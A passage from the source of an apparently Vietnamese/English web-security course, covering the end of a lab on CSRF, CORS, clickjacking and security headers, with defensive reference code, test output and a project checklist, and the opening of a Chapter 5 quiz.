  <li><strong>Câu 1: "API bên anh đã cấu hình danh sách trắng CORS rất chặt rồi, tại sao vẫn phải làm chống CSRF?"</strong><br><em>Trả lời ngắn:</em> CORS chỉ chặn trang web độc hại <em>đọc</em> dữ liệu phản hồi, chứ không ngăn trình duyệt gửi các yêu cầu đơn giản (simple request như form HTML hay POST <code>text/plain</code>) thẳng tới server mà không cần preflight. Cookie vẫn đi kèm yêu cầu nếu là <code>SameSite=None</code>, cookie legacy chưa khai báo <code>SameSite</code>, hoặc yêu cầu xuất phát từ một subdomain cùng site bị XSS (như <code>blog.labflow.vn</code>) nơi <code>SameSite=Lax</code> vẫn tự gắn cookie. Vì thế CORS không bao giờ thay thế lớp chống CSRF — chính <code>SameSite</code> + token CSRF + kiểm <code>Origin</code> chính xác (kèm ép JSON) mới là lớp phòng thủ thật cho thao tác <em>ghi</em>, còn CORS kiểm soát thao tác <em>đọc</em>.</li>
  <li><strong>Câu 2: "Bên đối tác muốn nhúng bảng lịch phòng của mình vào web của họ. Em làm sao cho nhúng được mà không mở cửa Clickjacking cho cả hệ thống?"</strong><br><em>Trả lời ngắn:</em> Tuyệt đối không nới lỏng toàn app. Giữ nguyên <code>CSP: frame-ancestors &apos;none&apos;</code> và <code>X-Frame-Options: DENY</code> cho mọi trang nhạy cảm/đăng nhập; chỉ tách riêng một tuyến nhúng chỉ-đọc (<code>/embed/...</code>) gắn <code>CSP: frame-ancestors &apos;self&apos; https://doi-tac-tin-cay.example</code>, không dùng <code>ALLOW-FROM</code> lỗi thời và không đặt nút đổi trạng thái trong widget đó.</li>
  <li><strong>Câu 3: "Vì sao không nên bật luôn <code>Strict-Transport-Security: max-age=63072000; includeSubDomains; preload</code> ngay từ ngày đầu dự án mới lên?"</strong><br><em>Trả lời ngắn:</em> Trình duyệt ghi nhớ HSTS suốt thời gian <code>max-age</code> và áp cho mọi tên miền phụ nếu có <code>includeSubDomains</code>. Nếu còn bất kỳ subdomain nào chưa có HTTPS hợp lệ (hoặc lỡ gửi HSTS trên HTTPS localhost), người dùng sẽ bị khoá cứng không truy cập được và xin rút khỏi danh sách preload mất nhiều tháng. Cần bật dần từ <code>max-age</code> ngắn, rà sạch mọi subdomain rồi mới bật <code>includeSubDomains</code> và <code>preload</code>.</li>
</ul>

<h3>✅ Lời giải tham khảo (làm xong mới đọc)</h3>
<p>Chỉ nên đọc tệp <code>chay/sec-5-5-lab/02-loi-giai-va-chuan.mjs</code> sau khi bạn đã tự viết thử <code>my-fix.mjs</code>. Dưới đây là bản đồ đọc 4 phần của lời giải chuẩn:</p>
<ul>
  <li><strong>Nhóm hàm tiện ích (đầu tệp):</strong> <code>timingSafeStringEqual</code> (kiểm độ dài byte + <code>crypto.timingSafeEqual</code>), <code>signCsrfToken</code> / <code>verifyCsrfToken</code> (ký HMAC-SHA256 buộc vào cặp <code>sessionId:nonce</code>), và <code>safeDownloadContentType</code> (hạ kiểu MIME chủ động và đuôi tệp nguy hiểm xuống <code>application/octet-stream</code>).</li>
  <li><strong><code>buildBaseHeaders</code>:</strong> Nguồn chân lý duy nhất cho <code>X-Content-Type-Options</code>, <code>Referrer-Policy</code>, <code>Permissions-Policy</code>, <code>COOP</code>, <code>CORP</code>, <code>X-XSS-Protection: 0</code>, <code>CSP</code> (tự chuyển <code>frame-ancestors</code> giữa widget nhúng và trang nhạy cảm), <code>X-Frame-Options: DENY</code> có điều kiện, HSTS chỉ bật khi HTTPS và <code>Cache-Control: no-store</code> có điều kiện.</li>
  <li><strong><code>applyStrictPrivateCors</code> &amp; nhánh <code>OPTIONS</code>:</strong> Kiểm <code>Set.has(origin)</code> chính xác chặn <code>null</code> và giả tiền tố/regex, luôn gắn <code>Vary: Origin</code>, cùng bộ kiểm preflight chặt phương thức/header kèm <code>Access-Control-Max-Age: 600</code>.</li>
  <li><strong><code>verifyCsrfGuard</code>:</strong> Bốn cổng tuần tự — ép <code>application/json</code> (<code>415</code>) → chặn <code>Sec-Fetch-Site: cross-site</code> (<code>403</code>) → kiểm <code>Origin</code>/<code>Referer</code> khớp danh sách trắng (<code>403</code>) → so khớp constant-time giữa cookie <code>__Host-csrf</code> với header <code>X-CSRF-Token</code> và xác minh chữ ký HMAC (<code>403</code>).</li>
</ul>

<pre><code class="language-javascript">// Dung nguyen ham verifyCsrfGuard tu chay/sec-5-5-lab/02-loi-giai-va-chuan.mjs (chay that tren may ban)
function verifyCsrfGuard(reqHeaders, session) {
  const ct = (reqHeaders[&apos;content-type&apos;] || &apos;&apos;).split(&apos;;&apos;)[0].trim().toLowerCase();
  if (ct !== &apos;application/json&apos;) {
    return { ok: false, status: 415, error: &apos;UNSUPPORTED_MEDIA_TYPE&apos; };
  }
  const fetchSite = (reqHeaders[&apos;sec-fetch-site&apos;] || &apos;&apos;).toLowerCase();
  if (fetchSite === &apos;cross-site&apos;) {
    return { ok: false, status: 403, error: &apos;CSRF_CROSS_SITE_BLOCKED&apos; };
  }
  const origin = reqHeaders.origin;
  if (origin) {
    if (origin === &apos;null&apos; || !ALLOWED_CORS_ORIGINS.has(origin)) {
      return { ok: false, status: 403, error: &apos;CSRF_ORIGIN_MISMATCH&apos; };
    }
  } else if (reqHeaders.referer) {
    let refOrigin = &apos;&apos;;
    try {
      refOrigin = new URL(reqHeaders.referer).origin;
    } catch {
      return { ok: false, status: 403, error: &apos;CSRF_INVALID_REFERER&apos; };
    }
    if (!ALLOWED_CORS_ORIGINS.has(refOrigin)) {
      return { ok: false, status: 403, error: &apos;CSRF_REFERER_MISMATCH&apos; };
    }
  } else {
    return { ok: false, status: 403, error: &apos;CSRF_MISSING_ORIGIN&apos; };
  }
  const cookies = parseCookies(reqHeaders.cookie || &apos;&apos;);
  const cookieToken = cookies[&apos;__Host-csrf&apos;] || &apos;&apos;;
  const headerToken = reqHeaders[&apos;x-csrf-token&apos;] || &apos;&apos;;
  if (!cookieToken || !headerToken) {
    return { ok: false, status: 403, error: &apos;CSRF_TOKEN_MISSING&apos; };
  }
  if (!timingSafeStringEqual(cookieToken, headerToken)) {
    return { ok: false, status: 403, error: &apos;CSRF_TOKEN_MISMATCH&apos; };
  }
  if (!verifyCsrfToken(headerToken, session.sid, csrfSecret)) {
    return { ok: false, status: 403, error: &apos;CSRF_TOKEN_INVALID_SIGNATURE&apos; };
  }
  return { ok: true };
}</code></pre>

<p>Chạy trực tiếp lời giải tham khảo để xác nhận luồng SPA hợp lệ chạy mượt, subdomain bị XSS bị chặn ngay ở cổng <code>403</code>, còn trang <code>404</code> vẫn mặc đủ áo giáp header:</p>

<pre><code class="language-bash">node chay/sec-5-5-lab/02-loi-giai-va-chuan.mjs</code></pre>

<div class="out">=== LAB 5 LOI GIAI CHUAN — KIEM CHUNG NHANH ===
Chuyen quyen hop le: status=200, owner=minh@labflow.edu.vn
Subdomain bi XSS (same-site): status=403, body={"error":"CSRF_ORIGIN_MISMATCH"}
Trang 404 van giu ao giap: status=404, nosniff=nosniff, HSTS=true, XFO=DENY</div>

<p>Tiếp theo, chạy bộ test chấm điểm 10/10 trên lời giải chuẩn (hoặc trên tệp <code>my-fix.mjs</code> của bạn sau khi đổi khối <code>import</code> ở dòng 7–12 tệp <code>03-bo-test-cham-diem.mjs</code> như mẫu ở mục Rubric):</p>

<pre><code class="language-bash">node --test chay/sec-5-5-lab/03-bo-test-cham-diem.mjs</code></pre>

<div class="out">✔ Test #1 (1.0d) — Cam GET doi trang thai &amp; chan form gia cross-site (1.455917ms)
✔ Test #2 (1.0d) — Chan form enctype="text/plain" gia JSON (0.176875ms)
✔ Test #3 (1.0d) — Chan diem mu same-site subdomain, kiem HMAC token bang timingSafeEqual, cho phep request hop le (0.271459ms)
✔ Test #4 (1.0d) — CORS rieng tu dung Set chinh xac, chan null &amp; bypass prefix/regex, kem Vary: Origin (0.2ms)
✔ Test #5 (1.0d) — Tach CORS public khong credentials &amp; Preflight OPTIONS nghiem ngat (0.143167ms)
✔ Test #6 (1.0d) — Trang bao mat /account/security khoa cung bang frame-ancestors none + XFO DENY + chan iframe (0.097541ms)
✔ Test #7 (1.0d) — Widget /embed/room-schedule chi mo rieng cho doi tac whitelist, khong mo toang (0.089584ms)
✔ Test #8 (1.0d) — HSTS chi gui tren HTTPS, xoa X-Powered-By/Server, tat X-XSS-Protection: 0 (0.078417ms)
✔ Test #9 (1.0d) — Chong MIME Sniffing khi tai tep &amp; chan ro token qua Referer khi dat lai mat khau (0.208833ms)
✔ Test #10 (1.0d) — Day du Permissions-Policy, COOP, CORP, Cache-Control va giu ao giap ca tren trang 404 (0.193375ms)
ℹ tests 10
ℹ suites 0
ℹ pass 10
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 67.495292</div>

<p>Cách đọc bảng kết quả <code>node --test</code> ở trên: mỗi dòng dấu tích <code>✔</code> xác nhận một bài test đạt (nếu trượt sẽ hiện dấu <code>✖</code> kèm sai lệch <code>assert</code>), còn khối <code>ℹ</code> xác nhận <code>tests 10</code>, <code>pass 10</code> và <code>fail 0</code>.</p>

<h3>🚀 Thử thách thêm (dành cho bạn muốn đi sâu hơn)</h3>
<ol>
  <li><strong>Tự soi header HTTP thật bằng <code>curl -sI</code> ngay trên máy cá nhân:</strong> Chạy server cục bộ tuỳ chọn <code>node chay/sec-5-5-lab/04-server-curl-cuc-bo.mjs</code> (chỉ nghe trên <code>127.0.0.1:18555</code>), mở terminal thứ hai rồi chạy <code>curl -sI -H "X-Forwarded-Proto: https" http://127.0.0.1:18555/account/security</code> và <code>curl -sI -H "X-Forwarded-Proto: https" http://127.0.0.1:18555/khong-ton-tai</code> (trên Windows PowerShell 5.1 dùng <code>curl.exe</code>) để tận mắt đọc từng dòng header thô. Xong việc bấm <code>Ctrl+C</code> để tắt server.</li>
  <li><strong>Thêm trang nút đăng nhập OAuth popup mà không làm yếu phần còn lại của app:</strong> Vì COOP là chính sách theo từng tài liệu và áp lên trang <em>mở</em> popup, hãy thêm tuyến trang đăng nhập <code>GET /auth/login</code> (trả HTML chứa nút mở popup "Đăng nhập bằng Google") chỉ nới riêng <code>Cross-Origin-Opener-Policy</code> thành <code>same-origin-allow-popups</code> trong khi <code>/account/security</code> và mọi tuyến khác vẫn giữ <code>same-origin</code>. Sau đó viết thêm Test #11 kiểm tra <code>Cross-Origin-Opener-Policy</code> của chính trang chứa nút đăng nhập (<code>/auth/login</code>) so với các tuyến nhạy cảm — không phải kiểm trên route callback.</li>
  <li><strong>Diễn tập bật CSP an toàn bằng <code>Content-Security-Policy-Report-Only</code>:</strong> Gắn thêm một header chế độ chỉ báo cáo trỏ về tuyến thu nhận cục bộ <code>POST /api/csp-report</code> để ghi nhận vi phạm mà chưa chặn người dùng thật, nối trực tiếp lại kiến thức <a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Bài 2.4</a>.</li>
</ol>

<h3>🛠 Mốc dự án 5 — Pháo đài Tầng Trình duyệt cho dự án xuyên suốt của bạn</h3>
<p>Giờ hãy áp trực tiếp cả 4 trụ cột Chương 5 vào đề tài xuyên suốt bạn đã đăng ký ở <a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Bắt đầu tại đây (1/2)</a> và <a href="/courses/web-security/learn?lessonSlug=sec-0-3-lab">Lab 0.3</a>. Bạn sẽ dựng <strong>Pháo đài Tầng Trình duyệt</strong> 4 lớp trong chính kho mã của mình, tiếp nối Mốc 1–4.</p>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Tầng 1 · Lá chắn CSRF đa lớp</span><span class="lz-v">Loại bỏ toàn bộ tuyến <code>GET</code> đổi trạng thái, ép <code>Content-Type: application/json</code> cho API JSON, cứng hoá cookie với tiền tố <code>__Host-</code> + <code>SameSite=Lax</code>, và kiểm <code>Sec-Fetch-Site</code> + <code>Origin</code> chính xác + token CSRF trên mọi thao tác ghi xác thực bằng cookie.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 2 · Cổng CORS danh sách trắng chính xác</span><span class="lz-v">Thay mọi quy tắc <code>origin: true</code>, wildcard hay regex lỏng lẻo bằng danh sách trắng <code>Set</code> đọc từ biến môi trường + <code>Vary: Origin</code>; giữ tuyến công khai không gắn credentials và siết chặt preflight <code>OPTIONS</code>.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 3 · Chính sách nhúng khung phân tách theo route</span><span class="lz-v">Gửi <code>CSP: frame-ancestors &apos;none&apos;</code> + <code>X-Frame-Options: DENY</code> cho mọi trang nhạy cảm/đăng nhập; chỉ tách riêng widget nhúng đối tác sang tuyến chỉ-đọc với danh sách trắng rõ ràng.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 4 · Áo giáp Header toàn diện &amp; cổng kiểm CI</span><span class="lz-v">Cấu hình HSTS (chỉ trên HTTPS production), <code>nosniff</code> + tải tệp đính kèm an toàn, <code>Referrer-Policy</code> (<code>no-referrer</code> ở URL mang token), <code>Permissions-Policy</code>, <code>COOP</code>/<code>CORP</code>, <code>Cache-Control: no-store</code>, cùng Nginx <code>always</code> để <code>404</code>/<code>500</code> không mất header; khoá bằng test CI.</span></div>
</div>

<h4>Mốc dự án 5 nghĩa là gì với từng đề tài gợi ý</h4>
<table>
  <thead>
    <tr><th>#</th><th>Đề tài dự án xuyên suốt</th><th>Đầu ra gia cố cụ thể ở Mốc 5</th></tr>
  </thead>
  <tbody>
    <tr><td>1</td><td><strong>LabFlow — API đặt phòng lab &amp; thiết bị trường học</strong></td><td>Chống CSRF đa lớp cho huỷ/chuyển quyền phòng; CORS chính xác cho <code>app.labflow.vn</code>; <code>frame-ancestors &apos;none&apos;</code> ở <code>/account/security</code> + danh sách trắng hẹp ở <code>/embed/room-schedule</code>; tải biên nhận an toàn + giữ đủ header trên <code>404</code>.</td></tr>
    <tr><td>2</td><td><strong>MiniLMS — Web bán khoá học mini &amp; cổng nộp bài</strong></td><td>Token CSRF + ép JSON ở tuyến mua khoá học và chấm điểm; CORS tách rõ danh mục công khai khỏi bảng điểm sinh viên; khoá nhúng khung trang thanh toán/chấm bài; <code>nosniff</code> + <code>application/octet-stream</code> khi tải bài nộp sinh viên.</td></tr>
    <tr><td>3</td><td><strong>CampusWallet — Ví điểm &amp; thanh toán thử căng-tin trường</strong></td><td>Không có <code>GET</code> chuyển điểm; CSRF ký HMAC + <code>Sec-Fetch-Site</code> trên lệnh chuyển điểm và hoàn tiền; CORS danh sách trắng kèm <code>Cache-Control: no-store</code> cho tuyến số dư; <code>frame-ancestors &apos;none&apos;</code> + <code>X-Frame-Options: DENY</code> cho mọi màn hình ví.</td></tr>
    <tr><td>4</td><td><strong>StudyHub — Mạng xã hội hỏi đáp &amp; ghi chú Markdown</strong></td><td>Chống CSRF cho xoá bài/đổi cài đặt tài khoản; danh sách trắng CORS tách bảng tin công khai khỏi bản nháp riêng tư; khoá nhúng khung trang hồ sơ/kiểm duyệt; header tải tệp đính kèm an toàn và <code>Referrer-Policy: no-referrer</code> ở link đặt lại mật khẩu.</td></tr>
    <tr><td>5</td><td><strong>ClinicDesk — Cổng đặt lịch phòng khám &amp; hồ sơ bệnh nhân</strong></td><td>Chống CSRF cho đổi lịch hẹn và cập nhật bệnh án; tuyệt đối không phản chiếu CORS trên hồ sơ bệnh nhân + <code>Cache-Control: no-store</code>; <code>frame-ancestors &apos;none&apos;</code> cho giao diện bác sĩ/bệnh nhân; HSTS + <code>nosniff</code> khi tải PDF kết quả khám.</td></tr>
    <tr><td>6</td><td><strong>TeamVault — Cổng chia sẻ tệp &amp; liên kết cho đồ án nhóm</strong></td><td>Chống CSRF cho đổi quyền chia sẻ và xoá tệp; CORS chặt kèm <code>Vary: Origin</code>; <code>nosniff</code> + <code>Content-Disposition: attachment</code> + hạ tệp tải lên HTML/SVG/JS thành <code>application/octet-stream</code>; <code>Referrer-Policy: no-referrer</code> trên trang liên kết chia sẻ bí mật.</td></tr>
    <tr><td>7</td><td><strong>Đề tài tự chọn</strong></td><td>Áp đủ 4 tầng phòng thủ trên vào thao tác ghi nhạy cảm nhất, API riêng tư, màn hình cấu hình và tuyến tải tệp/URL mang token của riêng bạn; ghi chú các điều chỉnh trong <code>README.md</code>.</td></tr>
  </tbody>
</table>

<div class="callout ok">
  <p><strong>🎯 Đạt khi (Checklist Mốc dự án 5):</strong></p>
  <ul>
    <li>Kho mã của bạn có cấu hình phòng thủ tầng trình duyệt (middleware + snippet Nginx nếu dùng) và bộ test hồi quy tự động phủ đủ CSRF, CORS, framing và header (kể cả trang <code>404</code>) chạy xanh trên CI.</li>
    <li>Tệp <code>docs/milestone-5-browser-shield.md</code> ghi rõ bảng phân vai header giữa Nginx và App, dán output <code>curl -sI</code> trước/sau khi gia cố trên bản chạy cục bộ/staging, và liệt kê các ngoại lệ có kiểm soát (như popup OAuth hoặc widget nhúng).</li>
    <li>Đẩy commit hoặc gắn tag (ví dụ <code>milestone-5-browser-shield</code>) và nộp link repo + tag ở khung nộp bài bên dưới.</li>
  </ul>
</div>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
  <ol>
    <li>Chạy <code>node chay/sec-5-5-lab/01-starter-lo-hong.mjs</code> và quan sát đủ 7 dòng báo đỏ mô phỏng 10 lỗ hổng ở bản khởi đầu.</li>
    <li>Tạo tệp <code>chay/sec-5-5-lab/my-fix.mjs</code> dựa trên khung bản khởi đầu, tự cài đặt đủ 4 lớp phòng thủ (xuất <code>createHardenedBrowserShieldApp</code>, <code>signCsrfToken</code>, <code>verifyCsrfToken</code>, <code>timingSafeStringEqual</code>).</li>
    <li>Sửa dòng 12 (khối <code>import</code> ở dòng 7–12) của <code>chay/sec-5-5-lab/03-bo-test-cham-diem.mjs</code> để <code>import</code> từ <code>./my-fix.mjs</code> rồi chạy <code>node --test chay/sec-5-5-lab/03-bo-test-cham-diem.mjs</code> tới khi xanh hết.</li>
    <li>Thử cố tình phá một chốt phòng thủ — ví dụ tạm comment dòng <code>resHeaders[&apos;Vary&apos;] = &apos;Origin&apos;</code> trong <code>applyStrictPrivateCors</code> hoặc bỏ <code>buildBaseHeaders</code> ở nhánh <code>404</code> trong <code>02-loi-giai-va-chuan.mjs</code> — chạy lại bộ test để tận mắt thấy đúng bài test đó bắt lỗi báo đỏ, rồi khôi phục lại.</li>
  </ol>
  <p><strong>Đạt khi:</strong> Lệnh <code>node --test chay/sec-5-5-lab/03-bo-test-cham-diem.mjs</code> in ra <code>tests 10</code>, <code>pass 10</code>, <code>fail 0</code> với chính tệp <code>my-fix.mjs</code> bạn viết, và bạn đã kiểm chứng việc gỡ 1 lớp phòng thủ khiến test báo đỏ ngay lập tức.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">CSRF (Cross-Site Request Forgery — Giả mạo yêu cầu liên trang)</span><span class="v">Kỹ thuật lừa trình duyệt của người đang đăng nhập tự gửi yêu cầu đổi trạng thái kèm cookie sang máy chủ mục tiêu.</span></div>
  <div class="kv"><span class="k">Signed Double-Submit Cookie (Cookie gửi đôi có ký số)</span><span class="v">Cơ chế chống CSRF phi trạng thái gắn token ký HMAC theo phiên vào cả cookie lẫn header tuỳ chỉnh rồi đối chiếu hai bên.</span></div>
  <div class="kv"><span class="k">Fetch Metadata (Siêu dữ liệu truy vấn: Sec-Fetch-Site / Sec-Fetch-Dest)</span><span class="v">Các header do chính trình duyệt tự gắn, báo cho server biết yêu cầu là cùng nguồn, cùng site hay khác site, và có đi từ iframe hay không.</span></div>
  <div class="kv"><span class="k">CORS (Cross-Origin Resource Sharing — Chia sẻ tài nguyên khác nguồn)</span><span class="v">Bộ header phản hồi HTTP cho phép nới lỏng có kiểm soát Chính sách Cùng Nguồn để đúng origin trong danh sách trắng được đọc dữ liệu.</span></div>
  <div class="kv"><span class="k">Vary: Origin (Chỉ thị phân tách bộ nhớ đệm theo nguồn)</span><span class="v">Header nhắc CDN và proxy không bao giờ đem phản hồi CORS cấp cho một origin trả nhầm cho origin khác.</span></div>
  <div class="kv"><span class="k">CSP frame-ancestors (Chỉ thị khung cha trong Chính sách Bảo mật Nội dung)</span><span class="v">Chỉ thị hiện đại quy định chính xác những nguồn cha nào được phép nhúng trang web vào bên trong thẻ khung (frame/iframe).</span></div>
  <div class="kv"><span class="k">HSTS (HTTP Strict Transport Security — Ép truyền tải bảo mật nghiêm ngặt)</span><span class="v">Header chỉ gửi qua HTTPS để trình duyệt ghi nhớ luôn nối bằng HTTPS cho tên miền đó, chặn tấn công hạ cấp giao thức.</span></div>
  <div class="kv"><span class="k">MIME Sniffing &amp; nosniff (Tự đoán kiểu nội dung &amp; lệnh tắt đoán)</span><span class="v">Hành vi trình duyệt tự đoán kiểu tệp dễ biến tệp văn bản tải lên thành mã chạy được; tắt bằng <code>X-Content-Type-Options: nosniff</code>.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
  <li>Phòng thủ tầng trình duyệt đứng trên 4 trụ cột khớp nhau: chống CSRF bảo vệ thao tác <em>ghi</em>, CORS kiểm soát quyền <em>đọc</em>, chính sách nhúng khung bảo vệ cú <em>bấm</em>, và bộ header bảo mật gia cố đường truyền, kiểu MIME, Referer cùng bộ nhớ đệm.</li>
  <li>Không bao giờ tin một viên đạn bạc duy nhất: <code>SameSite=Lax</code> vẫn còn điểm mù tên miền phụ cùng site (<code>same-site</code>) và tuyến <code>GET</code>, còn CORS chặt một mình không ngăn được form <code>POST</code> đơn giản.</li>
  <li>Luôn kiểm tra Origin CORS bằng danh sách trắng <code>Set</code> khớp chính xác kèm <code>Vary: Origin</code>; tuyệt đối không phản chiếu origin lạ hay <code>Origin: null</code> kèm credentials, và giữ tuyến công khai <code>*</code> không có credentials.</li>
  <li>Mặc định khoá mọi trang bằng <code>CSP: frame-ancestors &apos;none&apos;</code> và <code>X-Frame-Options: DENY</code>; chỉ mở khe nhúng chỉ-đọc hẹp trên tuyến widget riêng dành cho đối tác tin cậy.</li>
  <li>Gom header bảo mật vào một hàm tập trung (và thêm <code>always</code> trong Nginx) để cả trang <code>404</code>/<code>500</code> không bao giờ đi ra trần trụi, đồng thời chỉ phát HSTS trên kết nối HTTPS.</li>
  <li>Khoá chặt cả 4 lớp bằng bộ test hồi quy tự động để không lần sửa mã hay chỉnh proxy nào có thể lặng lẽ mở lại lỗ hổng Chương 5.</li>
</ul>

<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025</span><span class="lc-sub">Bản chuẩn OWASP mới nhất đối chiếu các phòng thủ Chương 5 vào A01:2025 Broken Access Control và A02:2025 Security Misconfiguration.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP CSRF Prevention Cheat Sheet</span><span class="lc-sub">Tài liệu chuẩn về Signed Double-Submit Cookie, Fetch Metadata, kiểm tra Origin và các giới hạn của SameSite.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS" target="_blank" rel="noopener">
  <span class="lc-ico">🌐</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — Cross-Origin Resource Sharing (CORS)</span><span class="lc-sub">Đặc tả chính thức về simple request, preflight OPTIONS, quy tắc credentials, Vary: Origin và Access-Control-Max-Age.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Clickjacking_Defense_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🪟</span>
  <span class="lc-body"><span class="lc-title">OWASP Clickjacking Defense Cheat Sheet</span><span class="lc-sub">Hướng dẫn chuẩn về CSP frame-ancestors, lớp dự phòng X-Frame-Options và vì sao JS frame-buster thất thủ trước iframe sandbox.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/HTTP_Headers_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🧰</span>
  <span class="lc-body"><span class="lc-title">OWASP HTTP Headers Cheat Sheet</span><span class="lc-sub">Checklist chuẩn production cho HSTS, nosniff, Referrer-Policy, Permissions-Policy, COOP/CORP và các header lỗi thời cần tắt.</span></span>
</a>
<a class="link-card" href="https://datatracker.ietf.org/doc/html/rfc6797" target="_blank" rel="noopener">
  <span class="lc-ico">📄</span>
  <span class="lc-body"><span class="lc-title">IETF RFC 6797 — HTTP Strict Transport Security (HSTS)</span><span class="lc-sub">Đặc tả chuẩn định nghĩa các chỉ thị HSTS và quy tắc trình duyệt bỏ qua header HSTS gửi qua HTTP thuần.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-5-6-quiz">
  <span class="lc-ico">📝</span>
  <span class="lc-body"><span class="lc-title">Bài tiếp theo: 5.6 — Kiểm tra Chương 5 (8 câu tình huống)</span><span class="lc-sub">Tự kiểm phản xạ về CSRF, CORS, Clickjacking và Header bảo mật trước khi bước sang Chương 6 (SSRF và tải file lên).</span></span>
</a>
<a class="link-card" href="/courses/nginx">
  <span class="lc-ico">⚙️</span>
  <span class="lc-body"><span class="lc-title">Khoá liên quan: Nginx</span><span class="lc-sub">Đi sâu vào giải mã TLS trên reverse proxy, quy tắc kế thừa add_header, từ khoá always và tránh trùng header trên VPS.</span></span>
</a>
</div>
`,
    },
    {
      title: "5.6 — Chapter 5 quiz|||5.6 — Kiểm tra Chương 5",
      slug: "sec-5-6-quiz",
      type: "QUIZ",
      isFreePreview: true,
      description: "Tám câu hỏi tình huống thực tế kiểm tra toàn bộ Chương 5: chống CSRF và điểm mù của SameSite=Lax, cấu hình CORS an toàn và giới hạn của SOP, chống Clickjacking bằng CSP frame-ancestors và X-Frame-Options, cùng checklist HTTP security headers (HSTS, nosniff, Referrer-Policy, COOP, Nginx add_header/always) và kiểm chứng bằng curl.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 5 · Lesson 5.6 · Quiz</span>
<h2>Check what stuck across CSRF, CORS, Clickjacking, and Security Headers</h2>
<p class="lead">Eight realistic code-review, incident-response, and deployment-hardening scenarios covering all of Chapter 5 (Lessons 5.1 to 5.4 and Lab 5.5). You have 20 minutes — read every request, response header, and config snippet like a backend engineer signing off a release before real student traffic hits production.</p>

<div class="callout ok">
<p><strong>Target score: 7/8 or higher.</strong> Every question is a realistic student-project (SWP391) or internship (OJT) scenario testing whether you match each browser defense — CSRF guards (5.1), CORS (5.2), framing headers (5.3), and security headers (5.4) — to the exact threat it actually stops, rather than memorizing header names. Remember our lab ethics rule: only test CSRF, CORS, framing, or header bypasses against your own local <code>127.0.0.1</code> demo apps.</p>
</div>

<h3>Self-check before you start</h3>
<p>Before starting the timer, ask yourself these six quick questions — if any one feels fuzzy, review that lesson first:</p>
<ul>
<li>Can I explain why browsers auto-attach cookies cross-site, what goes wrong when <code>SameSite</code> is omitted (Firefox/Safari and Chrome's 2-minute window), and which blind spots remain even with explicit <code>SameSite=Lax</code>? — review <a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Lesson 5.1</a>.</li>
<li>Can I choose a layered CSRF defense for an Express/Next.js or Spring Boot 3 app without using archived packages or disabling CSRF on cookie-based routes? — review <a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Lesson 5.1</a>.</li>
<li>Can I explain why reflecting arbitrary <code>Origin</code> or trusting <code>Origin: null</code> breaks credentialed CORS, and why a red CORS console error does not stop a simple request from changing server data? — review <a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">Lesson 5.2</a>.</li>
<li>Can I configure production CORS safely using an exact origin allowlist, <code>Vary: Origin</code>, and a single layer owning the headers? — review <a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">Lesson 5.2</a>.</li>
<li>Can I explain why CSRF tokens and JS frame-busters fail against Clickjacking, and lock framing down with HTTP <code>CSP: frame-ancestors</code> + <code>X-Frame-Options</code> while isolating partner widgets? — review <a href="/courses/web-security/learn?lessonSlug=sec-5-3-clickjacking">Lesson 5.3</a>.</li>
<li>Can I roll out HSTS safely in stages, avoid common traps with <code>nosniff</code> and OAuth popups, and catch missing Nginx security headers on static or 404 routes using <code>curl</code>? — review <a href="/courses/web-security/learn?lessonSlug=sec-5-4-header">Lesson 5.4</a>.</li>
</ul>

<h3>Chapter 5 mental map in 30 seconds</h3>
<p>In <strong>OWASP Top 10:2025</strong>, Chapter 5 maps to two primary risk categories:</p>
<ul>
<li><strong>A02:2025 Security Misconfiguration</strong> (formerly A05:2021): covers missing or sloppy browser-facing headers and policies such as reflected CORS, missing <code>frame-ancestors</code>, or dropped Nginx security headers.</li>
<li><strong>A01:2025 Broken Access Control</strong> (A01:2021): covers unauthorized state changes and cross-origin data reads when missing CSRF guards or overly permissive CORS let an external site abuse a logged-in user's session.</li>
</ul>
<p><strong>Everyday analogy:</strong> think of Chapter 5 as understanding what each built-in guard in an office building actually protects:</p>
<ul>
<li><strong>5.1 · CSRF:</strong> The mailroom automatically stamps your real signature on every envelope sent to accounting — unless you require a secret one-time slip (CSRF token) and check which hallway the envelope came from (<code>Sec-Fetch-Site</code>/<code>Origin</code>).</li>
<li><strong>5.2 · CORS:</strong> The tempered-glass window around the records room (SOP) lets outsiders submit forms at the slot, while CORS is the written pass deciding which specific partner office is allowed to READ the documents back through the glass.</li>
<li><strong>5.3 · Clickjacking:</strong> Even with a secret slip, a fraudster can tape an invisible glass sheet holding your real "Confirm transfer" button right over a fake prize-draw box — unless you forbid anyone from placing your UI inside a frame (<code>frame-ancestors 'none'</code>).</li>
